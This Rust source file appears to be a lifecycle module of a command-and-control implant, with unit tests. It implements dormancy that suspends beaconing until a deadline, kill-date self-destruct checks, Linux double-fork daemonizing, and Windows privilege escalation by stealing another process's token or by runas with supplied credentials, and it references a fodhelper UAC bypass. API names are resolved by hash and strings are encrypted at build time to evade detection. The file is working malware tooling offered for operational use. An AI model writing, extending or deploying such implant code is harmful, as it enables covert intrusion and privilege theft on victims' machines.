// src/agent/lifecycle.rs
//
// Agent lifecycle controls:
// - dormancy: suspend ALL tasking/network activity until a deadline or
// a wake event (wake file). Orthogonal to hibernation mode: dormancy
// parks the normal beacon loop before any connection attempt; the
// hibernation protocol itself is untouched.
// - elevate: privilege-elevation primitives - token theft from a
// target process (when running as SYSTEM / with SeImpersonate) and a
// CreateProcessWithLogonW runas fallback. The fodhelper UAC bypass
// chain lives in crate::agent::elevation.
// - daemonize: classic Linux double-fork + setsid + stdio detach. Hard
// contract: call before the tokio runtime and any threads exist
// (client.rs pre-runtime bootstrap).
// - set_dpi_awareness: Per-Monitor-V2 DPI awareness at startup so
// screenshots/captures and injected coordinates are not scaled.

use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Dormancy ───────────────────────────────────────────────────────────
//
// While dormant the agent makes NO network connections: it sleeps in
// bounded chunks, re-checking the deadline, the optional wake file, and
// the kill date each chunk. Wake sources, in order:
// 1. deadline expiry (unix timestamp),
// 2. wake file appears (RCM_DORMANCY_WAKE_FILE / dormancy:sleep arg),
// 3. process restart (a C2 dormancy:wake cannot arrive while dormant -
// that is the point of dormancy; wake only clears a deadline that
// has not parked the loop yet, e.g. between polls in active mode).

pub mod dormancy {
    use super::*;
    use std::sync::{Mutex, OnceLock};

    #[derive(Debug, Clone, Default)]
    struct DormancyState {
        /// Absolute unix timestamp to sleep until; None = not dormant.
        until: Option<i64>,
        /// Optional file whose appearance wakes the agent early.
        wake_file: Option<String>,
    }

    static STATE: OnceLock<Mutex<DormancyState>> = OnceLock::new();

    fn state() -> &'static Mutex<DormancyState> {
        STATE.get_or_init(|| Mutex::new(DormancyState::default()))
    }

    fn lock() -> std::sync::MutexGuard<'static, DormancyState> {
        state().lock().unwrap_or_else(|e| e.into_inner())
    }

    /// Parse a dormancy spec into an absolute unix deadline.
    /// Accepted forms:
    /// "+300" - seconds from now
    /// "90m" - duration with unit suffix (s/m/h/d)
    /// "1d12h" - composite durations
    /// "1893456000" - absolute unix timestamp
    /// The deadline must lie in the future and at most 366 days out.
    pub fn parse_dormancy_spec(spec: &str, now: i64) -> Result<i64, String> {
        let spec = spec.trim();
        if spec.is_empty() {
            return Err(aes_str!("dormancy: empty spec (use +<secs>, <N>[smhd], or a unix timestamp)"));
        }
        let deadline = if let Some(rel) = spec.strip_prefix('+') {
            let secs: i64 = rel.parse().map_err(|_| format!(
                "{}: '{}'", aes_str!("dormancy: invalid relative seconds"), rel))?;
            if secs <= 0 {
                return Err(aes_str!("dormancy: relative offset must be > 0"));
            }
            now.checked_add(secs)
                .ok_or_else(|| aes_str!("dormancy: deadline overflow"))?
        } else if spec.bytes().all(|b| b.is_ascii_digit()) {
            spec.parse::<i64>().map_err(|_| aes_str!("dormancy: invalid timestamp"))?
        } else {
            let secs = parse_duration_secs(spec)?;
            now.checked_add(secs)
                .ok_or_else(|| aes_str!("dormancy: deadline overflow"))?
        };
        if deadline <= now {
            return Err(aes_str!("dormancy: deadline is already in the past"));
        }
        const MAX_DORMANCY_SECS: i64 = 366 * 24 * 3600;
        if deadline - now > MAX_DORMANCY_SECS {
            return Err(aes_str!("dormancy: deadline more than 366 days out"));
        }
        Ok(deadline)
    }

    /// Parse a composite duration like "90m", "1d12h30m" into seconds.
    pub fn parse_duration_secs(spec: &str) -> Result<i64, String> {
        let mut total: i64 = 0;
        let mut num: i64 = 0;
        let mut saw_digit = false;
        for c in spec.chars() {
            if c.is_ascii_digit() {
                num = num
                    .checked_mul(10)
                    .and_then(|n| n.checked_add((c as i64) - ('0' as i64)))
                    .ok_or_else(|| aes_str!("dormancy: duration overflow"))?;
                saw_digit = true;
            } else {
                let unit = match c {
                    's' => 1i64,
                    'm' => 60,
                    'h' => 3600,
                    'd' => 86400,
                    other => return Err(format!("{}: '{}'", aes_str!("dormancy: unknown duration unit"), other)),
                };
                if !saw_digit {
                    return Err(format!("{}: '{}'", aes_str!("dormancy: unit without a number"), c));
                }
                total = total
                    .checked_add(num.checked_mul(unit).ok_or_else(|| aes_str!("dormancy: duration overflow"))?)
                    .ok_or_else(|| aes_str!("dormancy: duration overflow"))?;
                num = 0;
                saw_digit = false;
            }
        }
        if saw_digit {
            // Trailing bare number = seconds ("90m30" -> 90m30s).
            total = total.checked_add(num).ok_or_else(|| aes_str!("dormancy: duration overflow"))?;
        }
        if total <= 0 {
            return Err(aes_str!("dormancy: duration must be > 0"));
        }
        Ok(total)
    }

    /// Remaining dormancy seconds from `now`; <= 0 means expired. Pure.
    pub fn dormancy_remaining(until: i64, now: i64) -> i64 {
        until - now
    }

    /// Arm (or re-arm) dormancy until an absolute unix timestamp.
    pub fn set(until: i64, wake_file: Option<String>) {
        let mut s = lock();
        s.until = Some(until);
        if wake_file.is_some() {
            s.wake_file = wake_file;
        }
    }

    /// Disarm dormancy (dormancy:wake).
    pub fn clear() {
        let mut s = lock();
        s.until = None;
        s.wake_file = None;
    }

    /// Seconds remaining, None when not dormant.
    pub fn remaining() -> Option<i64> {
        let s = lock();
        s.until.map(|u| dormancy_remaining(u, chrono::Utc::now().timestamp()))
    }

    /// Operator-facing status line.
    pub fn status_string() -> String {
        let s = lock();
        match s.until {
            None => aes_str!("dormancy: inactive (agent tasks normally)"),
            Some(until) => {
                let now = chrono::Utc::now().timestamp();
                let rem = dormancy_remaining(until, now);
                if rem <= 0 {
                    aes_str!("dormancy: deadline passed (agent resumes on next loop)")
                } else {
                    let wf = match &s.wake_file {
                        Some(w) => w.clone(),
                        None => aes_str!("none"),
                    };
                    format!(
                        "{} {}s (until {}, wake file: {})",
                        aes_str!("dormancy: active, remaining"), rem, until, wf,
                    )
                }
            }
        }
    }

    /// Park the calling loop while dormant. Checks the deadline, the wake
    /// file, and the kill date every chunk (60 s max) so a dormant agent
    /// still honors sys:die-level lifecycle rules. Returns when dormancy
    /// ends. Hibernation-mode note: this does NOT alter the hibernation
    /// wire protocol - it only delays the next check-in.
    pub async fn park_if_dormant(kill_date: Option<i64>) {
        loop {
            let (rem, wake_file) = {
                let s = lock();
                match s.until {
                    None => break,
                    Some(until) => {
                        let rem = dormancy_remaining(until, chrono::Utc::now().timestamp());
                        (rem, s.wake_file.clone())
                    }
                }
            };
            if rem <= 0 {
                clear();
                break;
            }
            if let Some(kill_ts) = kill_date {
                if chrono::Utc::now().timestamp() > kill_ts {
                    crate::utils::self_destruct();
                }
            }
            if let Some(wf) = &wake_file {
                if std::path::Path::new(wf).exists() {
                    clear();
                    break;
                }
            }
            let chunk = rem.min(60).max(1) as u64;
            tokio::time::sleep(std::time::Duration::from_secs(chunk)).await;
        }
    }
}

// ── Daemonize (Linux) ──────────────────────────────────────────────────
//
// Classic double-fork: the first child detaches from the session
// (setsid), the second fork guarantees the daemon can never reacquire a
// controlling terminal. stdio is rebound to /dev/null. chdir("/") so the
// daemon does not pin a mount point.
//
// CONTRACT: this function forks. It must run before the tokio runtime
// spawns its worker threads - client.rs calls it from the pre-runtime
// bootstrap. Parents exit via libc::_exit so no destructors, atexit
// handlers, or tokio state run in a half-cloned process.

#[cfg(target_os = "linux")]
pub fn daemonize() -> Result<(), String> {
    unsafe {
        let pid = libc::fork();
        if pid < 0 {
            return Err(format!("{}: {}", aes_str!("daemonize: first fork failed"), std::io::Error::last_os_error()));
        }
        if pid > 0 {
            libc::_exit(0);
        }
        if libc::setsid() < 0 {
            return Err(format!("{}: {}", aes_str!("daemonize: setsid failed"), std::io::Error::last_os_error()));
        }
        // /E4: the agent never reads stdin; if a spawned child ever
        // inherits a tty, a background read would stop the whole process
        // group (SIGTTIN/SIGTTOU) and wedge the command queue forever.
        libc::signal(libc::SIGTTIN, libc::SIG_IGN);
        libc::signal(libc::SIGTTOU, libc::SIG_IGN);
        let pid2 = libc::fork();
        if pid2 < 0 {
            return Err(format!("{}: {}", aes_str!("daemonize: second fork failed"), std::io::Error::last_os_error()));
        }
        if pid2 > 0 {
            libc::_exit(0);
        }
        // Final daemon process.
        let _ = libc::chdir(c"/".as_ptr());
        let devnull = libc::open(c"/dev/null".as_ptr(), libc::O_RDWR);
        if devnull >= 0 {
            libc::dup2(devnull, 0);
            libc::dup2(devnull, 1);
            libc::dup2(devnull, 2);
            if devnull > 2 {
                libc::close(devnull);
            }
        }
    }
    Ok(())
}

#[cfg(not(target_os = "linux"))]
pub fn daemonize() -> Result<(), String> {
    Err(aes_str!("daemonize is Linux only"))
}

/// Pre-runtime hook: daemonize when RCM_DAEMONIZE=1. Called by the
/// bootstrap before the runtime exists; a no-op elsewhere.
pub fn daemonize_if_requested() -> Result<(), String> {
    #[cfg(target_os = "linux")]
    {
        let cfg = crate::agent::selfdefense::lifecycle_config()
            .as_ref()
            .map_err(|e| e.clone())?;
        if cfg.daemonize {
            return daemonize();
        }
    }
    Ok(())
}

// ── DPI awareness (Windows) ────────────────────────────────────────────
//
// Without DPI awareness the OS bitmap-scales our view of the desktop on
// high-DPI hosts: screenshots come out blurry and injected mouse
// coordinates land in the wrong place. Per-Monitor-V2 is the correct
// mode; fall back to the Vista-era SetProcessDPIAware when user32 is too
// old to know the context API. Best-effort: never fails startup.

#[cfg(target_os = "windows")]
pub fn set_dpi_awareness() -> &'static str {
    unsafe {
        type SetCtx = unsafe extern "system" fn(isize) -> i32;
        type SetAware = unsafe extern "system" fn() -> i32;
        static P_CTX: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        static P_OLD: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p_ctx = *P_CTX.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetProcessDpiAwarenessContext")));
        // DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 = (HANDLE)-4
        if p_ctx != 0 {
            let f: SetCtx = std::mem::transmute(p_ctx);
            if f(-4isize) != 0 {
                return "per-monitor-v2";
            }
        }
        let p_old = *P_OLD.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"user32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetProcessDPIAware")));
        if p_old != 0 {
            let f: SetAware = std::mem::transmute(p_old);
            if f() != 0 {
                return "system-aware (fallback)";
            }
        }
        "failed (non-fatal)"
    }
}

#[cfg(not(target_os = "windows"))]
pub fn set_dpi_awareness() -> &'static str {
    "n/a (non-Windows)"
}

// ── Elevation: token theft + runas fallback ────────────────────────────
//
// elevate:token <pid> <cmdline> - duplicate the primary token of a target
// process and spawn cmdline with it. Requires this process to hold
// SeDebug/SeImpersonate-grade access to the target (typical when running
// as SYSTEM). Honest failure modes: each Win32 call is checked and its
// error code reported; no silent fallbacks.
//
// elevate:runas <user> <password> <cmdline> - CreateProcessWithLogonW
// (LOGON_WITH_PROFILE). Fallback when no stealable token exists.
//
// The fodhelper UAC bypass (medium-integrity user -> elevated WITHOUT
// credentials) lives in crate::agent::elevation.

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ElevationChoice {
    /// Already elevated - nothing to do.
    AlreadyElevated,
    /// Duplicate a token from <pid> (needs SYSTEM/SeImpersonate context).
    TokenTheft,
    /// CreateProcessWithLogonW with explicit credentials.
    RunAs,
    /// fodhelper ms-settings hijack (medium-integrity user context).
    Fodhelper,
    /// No elevation path exists on this platform.
    Unsupported,
}

/// Decision table for `elevate:auto` and validation of explicit requests.
/// `is_windows` is a parameter so the table is testable on any host.
pub fn decide_elevation(
    requested: Option<&str>,
    is_elevated: bool,
    is_system: bool,
    is_windows: bool,
) -> Result<ElevationChoice, String> {
    if is_elevated && requested.is_none() {
        return Ok(ElevationChoice::AlreadyElevated);
    }
    match requested.map(|r| r.trim().to_ascii_lowercase()) {
        None => {
            if !is_windows {
                return Ok(ElevationChoice::Unsupported);
            }
            if is_system {
                Ok(ElevationChoice::TokenTheft)
            } else if !is_elevated {
                Ok(ElevationChoice::Fodhelper)
            } else {
                Ok(ElevationChoice::AlreadyElevated)
            }
        }
        Some(r) => match r.as_str() {
            "token" => {
                if !is_windows { return Err(aes_str!("elevate:token is Windows only")); }
                if !is_system && !is_elevated {
                    return Err(aes_str!(
                        "elevate:token needs an elevated/SYSTEM context to open a foreign process token"
                    ));
                }
                Ok(ElevationChoice::TokenTheft)
            }
            "runas" => {
                if !is_windows { return Err(aes_str!("elevate:runas is Windows only (no CreateProcessWithLogonW)")); }
                Ok(ElevationChoice::RunAs)
            }
            "uac" | "fodhelper" => {
                if !is_windows { return Err(aes_str!("elevate:uac is Windows only")); }
                if is_elevated { return Err(aes_str!("elevate:uac refused - already elevated")); }
                Ok(ElevationChoice::Fodhelper)
            }
            other => Err(format!(
                "{}: '{}' (use token | runas | uac)",
                aes_str!("elevate: unknown method"), other
            )),
        },
    }
}

/// Is the current process token a member of the local Administrators
/// group (i.e. elevated)? Windows: CheckTokenMembership against the
/// Administrators alias SID. Elsewhere: uid 0 counts as elevated.
pub fn is_elevated() -> bool {
    #[cfg(target_os = "windows")]
    {
        unsafe {
            type CreateWellKnownSid = unsafe extern "system" fn(i32, *mut u8, *mut u8, *mut u32) -> i32;
            type CheckTokenMembership = unsafe extern "system" fn(isize, *const u8, *mut i32) -> i32;
            static P_MK: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            static P_CHK: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p_mk = *P_MK.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CreateWellKnownSid")));
            let p_chk = *P_CHK.get_or_init(||
                crate::agent::injection::win_resolve::resolve_ptr(
                    b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"CheckTokenMembership")));
            if p_mk == 0 || p_chk == 0 { return false; }
            let mk: CreateWellKnownSid = std::mem::transmute(p_mk);
            let chk: CheckTokenMembership = std::mem::transmute(p_chk);
            // WinBuiltinAdministratorsSid = 26; SID buffer: 68 bytes is enough.
            let mut sid = [0u8; 68];
            let mut cb = sid.len() as u32;
            if mk(26, std::ptr::null_mut(), sid.as_mut_ptr(), &mut cb) == 0 {
                return false;
            }
            let mut member: i32 = 0;
            // NULL token = check against the current thread/process token.
            chk(0, sid.as_ptr(), &mut member);
            member != 0
        }
    }
    #[cfg(unix)]
    {
        unsafe { libc::geteuid() == 0 }
    }
    #[cfg(not(any(target_os = "windows", unix)))]
    {
        false
    }
}

/// elevate:token - duplicate the primary token of `pid` and spawn
/// `cmdline` with it. Windows only.
#[cfg(target_os = "windows")]
pub fn elevate_token_theft(pid: u32, cmdline: &str) -> Result<String, String> {
    unsafe {
        unsafe fn resolve(module: &'static [u8], name: &[u8]) -> usize {
            crate::agent::injection::win_resolve::resolve_ptr(
                module, crate::agent::injection::win_resolve::fnv1a_32(name))
        }
        type OpenProcess = unsafe extern "system" fn(u32, i32, u32) -> isize;
        type OpenProcessToken = unsafe extern "system" fn(isize, u32, *mut isize) -> i32;
        type DuplicateTokenEx = unsafe extern "system" fn(isize, u32, *const u8, i32, i32, *mut isize) -> i32;
        type CreateProcessWithTokenW = unsafe extern "system" fn(
            isize, u32, *const u16, *mut u16, u32, *const u8, *const u16, *const u8, *mut u8) -> i32;
        type GetLastError = unsafe extern "system" fn() -> u32;
        type CloseHandle = unsafe extern "system" fn(isize) -> i32;

        let p_open = resolve(b"kernel32.dll\0", b"OpenProcess");
        let p_tok = resolve(b"advapi32.dll\0", b"OpenProcessToken");
        let p_dup = resolve(b"advapi32.dll\0", b"DuplicateTokenEx");
        let p_ctw = resolve(b"advapi32.dll\0", b"CreateProcessWithTokenW");
        let p_err = resolve(b"kernel32.dll\0", b"GetLastError");
        let p_close = resolve(b"kernel32.dll\0", b"CloseHandle");
        if p_open == 0 || p_tok == 0 || p_dup == 0 || p_ctw == 0 || p_err == 0 {
            return Err(aes_str!("elevate:token: failed to resolve advapi32/kernel32 entry points"));
        }
        let open: OpenProcess = std::mem::transmute(p_open);
        let open_tok: OpenProcessToken = std::mem::transmute(p_tok);
        let dup_tok: DuplicateTokenEx = std::mem::transmute(p_dup);
        let create_wt: CreateProcessWithTokenW = std::mem::transmute(p_ctw);
        let last_error: GetLastError = std::mem::transmute(p_err);
        let close: CloseHandle = if p_close != 0 { std::mem::transmute(p_close) } else { return Err(aes_str!("elevate:token: CloseHandle unresolved")); };

        // PROCESS_QUERY_LIMITED_INFORMATION suffices to open the token.
        const PROCESS_QUERY_LIMITED_INFORMATION: u32 = 0x1000;
        const TOKEN_DUPLICATE: u32 = 0x0002;
        const TOKEN_QUERY: u32 = 0x0008;
        const TOKEN_ALL_ACCESS: u32 = 0xF01FF;
        const SECURITY_IMPERSONATION: i32 = 2;
        const TOKEN_PRIMARY: i32 = 1;

        let hproc = open(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid);
        if hproc == 0 {
            return Err(format!("{} {} ({} {})", aes_str!("elevate:token: OpenProcess pid"), pid, aes_str!("gle"), last_error()));
        }
        let mut htok: isize = 0;
        if open_tok(hproc, TOKEN_DUPLICATE | TOKEN_QUERY, &mut htok) == 0 {
            let e = last_error();
            close(hproc);
            return Err(format!("{} ({} {})", aes_str!("elevate:token: OpenProcessToken failed"), aes_str!("gle"), e));
        }
        close(hproc);

        let mut hdup: isize = 0;
        if dup_tok(htok, TOKEN_ALL_ACCESS, std::ptr::null(), SECURITY_IMPERSONATION, TOKEN_PRIMARY, &mut hdup) == 0 {
            let e = last_error();
            close(htok);
            return Err(format!("{} ({} {})", aes_str!("elevate:token: DuplicateTokenEx failed"), aes_str!("gle"), e));
        }
        close(htok);

        use std::os::windows::ffi::OsStrExt;
        let mut wide: Vec<u16> = std::ffi::OsStr::new(cmdline)
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();

        // STARTUPINFOW (104 bytes) / PROCESS_INFORMATION (24 bytes) laid
        // out as raw byte buffers - only cb and the pid matter to us.
        let mut si = [0u8; 104];
        si[0..4].copy_from_slice(&104u32.to_le_bytes());
        let mut pi = [0u8; 24];

        let ok = create_wt(
            hdup,
            0, // LOGON_WITH_PROFILE
            std::ptr::null(),
            wide.as_mut_ptr(),
            0,
            std::ptr::null(),
            std::ptr::null(),
            si.as_ptr(),
            pi.as_mut_ptr(),
        );
        if ok == 0 {
            let e = last_error();
            close(hdup);
            return Err(format!("{} ({} {})", aes_str!("elevate:token: CreateProcessWithTokenW failed"), aes_str!("gle"), e));
        }
        let child_pid = u32::from_le_bytes([pi[16], pi[17], pi[18], pi[19]]);
        close(hdup);
        Ok(format!(
            "{} pid {} -> {} (pid {})",
            aes_str!("[+] elevate:token spawned"), pid, cmdline, child_pid
        ))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn elevate_token_theft(_pid: u32, _cmdline: &str) -> Result<String, String> {
    Err(aes_str!("elevate:token is Windows only"))
}

/// elevate:runas - CreateProcessWithLogonW fallback with explicit creds.
/// User form: "user", "DOMAIN\\user", or "user@domain" (UPN).
#[cfg(target_os = "windows")]
pub fn elevate_runas(user: &str, password: &str, cmdline: &str) -> Result<String, String> {
    unsafe {
        unsafe fn resolve(module: &'static [u8], name: &[u8]) -> usize {
            crate::agent::injection::win_resolve::resolve_ptr(
                module, crate::agent::injection::win_resolve::fnv1a_32(name))
        }
        type CreateProcessWithLogonW = unsafe extern "system" fn(
            *const u16, *const u16, *const u16, u32, *const u16, *mut u16,
            u32, *const u8, *const u16, *const u8, *mut u8) -> i32;
        type GetLastError = unsafe extern "system" fn() -> u32;

        let p = resolve(b"advapi32.dll\0", b"CreateProcessWithLogonW");
        let p_err = resolve(b"kernel32.dll\0", b"GetLastError");
        if p == 0 || p_err == 0 {
            return Err(aes_str!("elevate:runas: CreateProcessWithLogonW unresolved"));
        }
        let create: CreateProcessWithLogonW = std::mem::transmute(p);
        let last_error: GetLastError = std::mem::transmute(p_err);

        use std::os::windows::ffi::OsStrExt;
        let wide = |s: &str| -> Vec<u16> {
            std::ffi::OsStr::new(s).encode_wide().chain(std::iter::once(0)).collect()
        };
        // Split DOMAIN\user; UPN forms pass the whole string as username
        // with a null domain (documented CreateProcessWithLogonW behavior).
        let (user_part, domain_part) = match user.split_once('\\') {
            Some((d, u)) => (u.to_string(), Some(d.to_string())),
            None => (user.to_string(), None),
        };
        let user_w = wide(&user_part);
        let domain_w = domain_part.as_deref().map(wide);
        let pass_w = wide(password);
        let mut cmd_w = wide(cmdline);

        let mut si = [0u8; 104];
        si[0..4].copy_from_slice(&104u32.to_le_bytes());
        let mut pi = [0u8; 24];

        let ok = create(
            user_w.as_ptr(),
            domain_w.as_deref().map(|d| d.as_ptr()).unwrap_or(std::ptr::null()),
            pass_w.as_ptr(),
            1, // LOGON_WITH_PROFILE
            std::ptr::null(),
            cmd_w.as_mut_ptr(),
            0,
            std::ptr::null(),
            std::ptr::null(),
            si.as_ptr(),
            pi.as_mut_ptr(),
        );
        if ok == 0 {
            return Err(format!(
                "{} {} ({} {})",
                aes_str!("elevate:runas failed for user"), user_part, aes_str!("gle"), last_error()
            ));
        }
        let child_pid = u32::from_le_bytes([pi[16], pi[17], pi[18], pi[19]]);
        Ok(format!(
            "{} {} -> {} (pid {})",
            aes_str!("[+] elevate:runas spawned"), user_part, cmdline, child_pid
        ))
    }
}

#[cfg(not(target_os = "windows"))]
pub fn elevate_runas(_user: &str, _password: &str, _cmdline: &str) -> Result<String, String> {
    Err(aes_str!("elevate:runas is Windows only"))
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::dormancy::*;
    use super::*;

    // ── dormancy clock math ─────────────────────────────────────────────

    #[test]
    fn spec_relative_seconds() {
        assert_eq!(parse_dormancy_spec("+300", 1000).unwrap(), 1300);
        assert!(parse_dormancy_spec("+0", 1000).is_err());
        assert!(parse_dormancy_spec("+abc", 1000).is_err());
    }

    #[test]
    fn spec_absolute_timestamp() {
        assert_eq!(parse_dormancy_spec("5000", 1000).unwrap(), 5000);
        // Past timestamps are rejected.
        assert!(parse_dormancy_spec("500", 1000).is_err());
    }

    #[test]
    fn spec_duration_units() {
        assert_eq!(parse_dormancy_spec("90s", 0).unwrap(), 90);
        assert_eq!(parse_dormancy_spec("90m", 0).unwrap(), 5400);
        assert_eq!(parse_dormancy_spec("2h", 0).unwrap(), 7200);
        assert_eq!(parse_dormancy_spec("1d", 0).unwrap(), 86400);
        assert_eq!(parse_dormancy_spec("1d12h30m", 0).unwrap(), 86400 + 43200 + 1800);
        // Trailing bare number counts as seconds.
        assert_eq!(parse_dormancy_spec("90m30", 0).unwrap(), 5430);
        assert!(parse_dormancy_spec("m30", 0).is_err());
        assert!(parse_dormancy_spec("10x", 0).is_err());
    }

    #[test]
    fn spec_rejects_far_future() {
        let now = 1_700_000_000i64;
        let far = now + 400 * 24 * 3600;
        assert!(parse_dormancy_spec(&far.to_string(), now).is_err());
        let ok = now + 30 * 24 * 3600;
        assert_eq!(parse_dormancy_spec(&ok.to_string(), now).unwrap(), ok);
    }

    #[test]
    fn duration_overflow_is_an_error_not_wrap() {
        assert!(parse_duration_secs("99999999999999999999d").is_err());
    }

    #[test]
    fn remaining_math() {
        assert_eq!(dormancy_remaining(2000, 1000), 1000);
        assert_eq!(dormancy_remaining(1000, 1000), 0);
        assert!(dormancy_remaining(500, 1000) < 0);
    }

    #[test]
    fn dormancy_state_set_clear() {
        let now = chrono::Utc::now().timestamp();
        set(now + 3600, Some("/tmp/a6-wake-test".into()));
        let rem = remaining().unwrap();
        assert!(rem > 3500 && rem <= 3600);
        let s = status_string();
        assert!(s.contains("active"), "status: {s}");
        clear();
        assert!(remaining().is_none());
        assert!(status_string().contains("inactive"));
    }

    // ── elevate decision table ──────────────────────────────────────────

    #[test]
    fn elevate_auto_table() {
        // Auto on non-Windows: unsupported.
        assert_eq!(decide_elevation(None, false, false, false).unwrap(), ElevationChoice::Unsupported);
        // Auto on Windows as plain user: fodhelper.
        assert_eq!(decide_elevation(None, false, false, true).unwrap(), ElevationChoice::Fodhelper);
        // Auto on Windows as SYSTEM: token theft.
        assert_eq!(decide_elevation(None, false, true, true).unwrap(), ElevationChoice::TokenTheft);
        // Auto while elevated: nothing to do.
        assert_eq!(decide_elevation(None, true, false, true).unwrap(), ElevationChoice::AlreadyElevated);
        assert_eq!(decide_elevation(None, true, true, true).unwrap(), ElevationChoice::AlreadyElevated);
    }

    #[test]
    fn elevate_explicit_table() {
        // Explicit token request from a user context is refused honestly.
        assert!(decide_elevation(Some("token"), false, false, true).is_err());
        assert_eq!(decide_elevation(Some("token"), false, true, true).unwrap(), ElevationChoice::TokenTheft);
        assert_eq!(decide_elevation(Some("token"), true, false, true).unwrap(), ElevationChoice::TokenTheft);
        // runas is valid from any Windows context.
        assert_eq!(decide_elevation(Some("runas"), false, false, true).unwrap(), ElevationChoice::RunAs);
        // uac refused when already elevated (would be a no-op).
        assert!(decide_elevation(Some("uac"), true, false, true).is_err());
        assert_eq!(decide_elevation(Some("fodhelper"), false, false, true).unwrap(), ElevationChoice::Fodhelper);
        // Platform gating.
        assert!(decide_elevation(Some("token"), false, true, false).is_err());
        assert!(decide_elevation(Some("runas"), false, false, false).is_err());
        assert!(decide_elevation(Some("uac"), false, false, false).is_err());
        // Unknown method fails fast.
        assert!(decide_elevation(Some("魔法"), false, false, true).is_err());
    }

    #[test]
    fn is_elevated_returns_bool_without_panic() {
        let _ = is_elevated();
    }

    // ── non-Windows elevation stubs are honest ──────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn elevation_stubs_err_on_non_windows() {
        assert!(elevate_token_theft(4, "cmd.exe").unwrap_err().contains("Windows only"));
        assert!(elevate_runas("u", "p", "cmd.exe").unwrap_err().contains("Windows only"));
    }

    #[cfg(not(target_os = "linux"))]
    #[test]
    fn daemonize_stub_errs_off_linux() {
        assert!(daemonize().unwrap_err().contains("Linux only"));
    }

    #[test]
    fn dpi_awareness_is_callable() {
        // Best-effort; value depends on platform and API availability.
        let _ = set_dpi_awareness();
    }
}
